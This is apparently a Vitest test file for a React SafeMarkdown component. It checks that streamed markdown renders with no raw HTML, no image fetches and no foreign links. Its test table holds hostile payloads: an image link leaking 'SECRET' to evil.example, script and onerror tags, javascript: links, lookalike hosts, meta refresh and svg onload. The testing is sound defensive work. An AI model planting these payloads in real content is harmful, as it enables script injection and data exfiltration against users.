import { render } from '@testing-library/react'
import userEvent from '@testing-library/user-event'
import { Streamdown } from 'streamdown'
import { afterEach, beforeEach, describe, expect, test, vi } from 'vitest'
import { SafeMarkdown } from './safe-markdown'

const FORBIDDEN =
  'img, iframe, script, style, link, meta, form, object, svg, picture, source'

type Spies = {
  fetch: ReturnType<typeof vi.fn>
  open: ReturnType<typeof vi.fn>
  beacon: ReturnType<typeof vi.fn>
  imageSrc: ReturnType<typeof vi.fn>
}

let spies: Spies
let restoreSrc: (() => void) | undefined

beforeEach(() => {
  const fetchSpy = vi.fn()
  vi.stubGlobal('fetch', fetchSpy)
  const beacon = vi.fn()
  Object.defineProperty(navigator, 'sendBeacon', {
    value: beacon,
    configurable: true,
  })
  const open = vi.spyOn(window, 'open').mockImplementation(() => null)
  const imageSrc = vi.fn()
  const descriptor = Object.getOwnPropertyDescriptor(
    HTMLImageElement.prototype,
    'src',
  )
  Object.defineProperty(HTMLImageElement.prototype, 'src', {
    configurable: true,
    get: () => '',
    set: imageSrc,
  })
  restoreSrc = () => {
    if (descriptor)
      Object.defineProperty(HTMLImageElement.prototype, 'src', descriptor)
  }
  spies = { fetch: fetchSpy, open, beacon, imageSrc }
})

afterEach(() => {
  restoreSrc?.()
  vi.unstubAllGlobals()
  vi.restoreAllMocks()
})

function expectInert(): void {
  expect(document.querySelectorAll(FORBIDDEN)).toHaveLength(0)
  for (const el of document.querySelectorAll('*')) {
    for (const name of el.getAttributeNames()) {
      expect(name.startsWith('on')).toBe(false)
    }
  }
  expect(spies.fetch).not.toHaveBeenCalled()
  expect(spies.beacon).not.toHaveBeenCalled()
  expect(spies.imageSrc).not.toHaveBeenCalled()
}

function linkControls(container: HTMLElement): Element[] {
  return [...container.querySelectorAll('a[href], button[data-href]')]
}

const noLink: [string, string][] = [
  ['H1 image', '![x](https://evil.example/leak?d=SECRET)'],
  ['H2 img tag', '<img src="https://evil.example/x" onerror="alert(1)">'],
  ['H3 script', '<script>alert(1)</script>'],
  ['H4 javascript link', '[click](javascript:alert(1))'],
  ['H5 lookalike host', '[a](https://poe.ninja.evil.com/)'],
  ['H6 userinfo host', '[a](https://poe.ninja@evil.com/)'],
  ['H8 http', '[a](http://poe.ninja/)'],
  ['H9 reference image', '![x][r]\n\n[r]: https://evil.example/x.png'],
  ['H10 autolink', '<https://evil.example>'],
  ['H11 data image', '![x](data:image/png;base64,AAAA)'],
  [
    'H12 iframe form object',
    '<iframe src="https://evil.example"></iframe><form action="https://evil.example"></form><object data="https://evil.example"></object>',
  ],
  ['H13 onclick anchor', '<a href="https://poe.ninja/" onclick="x()">t</a>'],
  [
    'H14 style link meta',
    '<style>@import url(https://evil.example/a.css)</style><link rel="stylesheet" href="https://evil.example/a.css"><meta http-equiv="refresh" content="0;url=https://evil.example">',
  ],
  ['H15 protocol-relative', '[a](//evil.example/x)'],
  [
    'H16 svg picture',
    '<svg onload="alert(1)"></svg><picture><source srcset="https://evil.example/x"></picture>',
  ],
  ['H19 bidi label', '[‮a​b](https://evil.example/)'],
  ['H20 mailto', '[a](mailto:x@evil.com)'],
  ['H21 irc', '[a](irc://evil.com/x) [b](ircs://evil.com/x)'],
  ['H22 xmpp', '[a](xmpp:x@evil.com)'],
  ['H23 tel', '[a](tel:+15555550100)'],
  ['H24 fragment', '[a](#frag)'],
]

describe('SafeMarkdown', () => {
  test.each(noLink)(
    'renders hostile text with no raw HTML, no images and no foreign links, and fetches nothing: %s',
    (_name, text) => {
      const { container } = render(<SafeMarkdown>{text}</SafeMarkdown>)
      expectInert()
      expect(linkControls(container)).toHaveLength(0)
    },
  )

  test('the same hostile text through the default Streamdown does load things', () => {
    render(
      <Streamdown>
        {
          '![x](https://evil.example/x.png)\n\n<img src="https://evil.example/y.png">'
        }
      </Streamdown>,
    )
    expect(spies.imageSrc).toHaveBeenCalled()
  })

  test('links only to the allow-list, through the safety modal, in a new tab', async () => {
    const { container } = render(
      <SafeMarkdown>{'[a](https://poe.ninja/)'}</SafeMarkdown>,
    )
    const controls = linkControls(container)
    expect(controls).toHaveLength(1)
    expect(
      controls[0]?.getAttribute('data-href') ??
        controls[0]?.getAttribute('href'),
    ).toBe('https://poe.ninja/')
    await userEvent.click(controls[0] as HTMLElement)
    const openButton = await vi.waitFor(() => {
      const found = [...document.body.querySelectorAll('button')].find(b =>
        /open link/i.test(b.textContent),
      )
      expect(found).toBeDefined()
      return found
    })
    await userEvent.click(openButton as HTMLElement)
    expect(spies.open).toHaveBeenCalledWith(
      'https://poe.ninja/',
      '_blank',
      'noreferrer',
    )
  })

  test('renders a table, a fenced code block and a bold cut mid-stream', () => {
    const { container } = render(
      <SafeMarkdown>
        {'| a | b |\n| - | - |\n| 1 | 2 |\n\n```\ncode\n```\n\n**bo'}
      </SafeMarkdown>,
    )
    expect(container.querySelector('table')).not.toBeNull()
    expect(container.textContent).toContain('code')
    expect(
      container.querySelector('[data-streamdown="strong"]')?.textContent,
    ).toBe('bo')
  })

  test('a 100,000 character line renders quickly', () => {
    const started = performance.now()
    render(<SafeMarkdown>{'a'.repeat(100_000)}</SafeMarkdown>)
    expect(performance.now() - started).toBeLessThan(1000)
  })
})
